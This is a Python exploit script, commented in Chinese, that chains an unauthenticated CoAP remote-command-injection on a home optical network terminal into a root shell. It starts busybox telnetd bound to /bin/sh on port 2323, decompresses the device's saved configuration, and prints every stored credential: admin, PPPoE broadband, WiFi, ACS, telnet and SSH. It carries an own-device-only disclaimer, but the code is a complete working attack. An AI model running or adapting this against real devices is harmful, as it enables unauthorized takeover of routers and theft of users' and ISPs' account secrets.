#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""一键链路 1: CoAP RCE -> 拉 telnetd -> 导出配置快照 -> 提取全部凭据。

流程:
  1. POST /qlink/wlantest {"LinuxOrder": ...} 验证未认证 RCE
  2. busybox telnetd -l /bin/sh -p 2323 起稳定 shell 通道
  3. 解包 /config/work/lastgood.xml (gzip+tar) 得到启动配置快照
  4. 提取快照中全部明文凭据字段 (超密/宽带/WiFi/ACS/telnet/ssh)

用法: python ont_privacy_dump.py [--host 192.168.1.1]
注意: 仅用于自有设备授权测试; 提取结果含敏感凭据, 请妥善保管。
"""
import sys, json, re
from ont_coap import rce
from ont_telnet import Telnet

HOST = "192.168.1.1"

CRED_FIELDS = [
    "aucTeleAccountName", "aucTeleAccountPassword",      # 超级管理员 (动态轮换)
    "aucUserAccountName", "aucUserAccountPassword",      # 普通用户
    "aucConnReqName", "aucConnReqPassword",              # ACS 连接请求凭据
    "aucTelnetUserName", "aucTelnetPassword",            # telnet
    "aucSSHUserName", "aucSSHPassword",                  # ssh
    "aucWanUserName", "aucWanPassword",                  # PPPoE 宽带
    "aucWifiSsid", "aucWifiPassword",                    # WiFi
]


def coap(cmd, timeout=6):
    r = rce(cmd, timeout=timeout)
    if r is None:
        raise SystemExit("[!] CoAP 无响应 (设备限流/丢包, 稍后重试)")
    return r["payload"].decode("utf-8", "replace")


def main():
    print("[1] 验证 CoAP 未认证 RCE ...")
    out = coap("id")
    print("    ", out.strip()[:120])
    if "uid=1001" not in out:
        print("[!] 注入点行为与预期不符 (uid=1001, gid=1000 CMCCAdmin, groups=0(root))")

    print("[2] 拉起 telnetd (2323) ...")
    coap("/bin/busybox telnetd -l /bin/sh -p 2323; echo TELNETD_UP")

    import time; time.sleep(2)
    print("[3] 解包配置快照 ...")
    t = Telnet(host=HOST, port=2323, timeout=6)
    t.read_until(timeout=8)
    t.cmd("cd /tmp; /bin/busybox rm -f lg.gz lg; /bin/busybox cp -f /config/work/lastgood.xml /tmp/lg.gz;"
          " /bin/busybox gzip -d -f /tmp/lg.gz; /bin/busybox tar -xf /tmp/lg -C /tmp", timeout=10)
    out = t.cmd("/bin/busybox ls /tmp/tmp/.lastgood_decrypt.xml", marker=b"$ ", timeout=6)
    if "lastgood_decrypt" not in out:
        print("[!] 快照解包失败:", out)
        return 1

    print("[4] 提取凭据字段 ...")
    out = t.cmd("X=/tmp/tmp/.lastgood_decrypt.xml; for F in " + " ".join(CRED_FIELDS) +
                '; do /bin/busybox grep -a -o "Name=\\"$F\\" Value=\\"[^\\"]*\\"" $X; done',
                marker=b"$ ", timeout=12)
    t.close()
    # 拉回本地完整快照以便分析 (可选)
    print()
    for line in out.replace("\r", "").split("\n"):
        m = re.match(r'Name="(\w+)" Value="(.*)"', line.strip())
        if m:
            k, v = m.groups()
            shown = v if v else "(空)"
            print(f"  {k:28s} = {shown}")
    print("\n[OK] 完整快照在设备 /tmp/tmp/.lastgood_decrypt.xml, 可自行拉回分析")
    print("[!] 以上凭据为高敏感信息, 不要泄露。超密为动态轮换值, 重启后需重新提取。")
    return 0


if __name__ == "__main__":
    sys.exit(main())
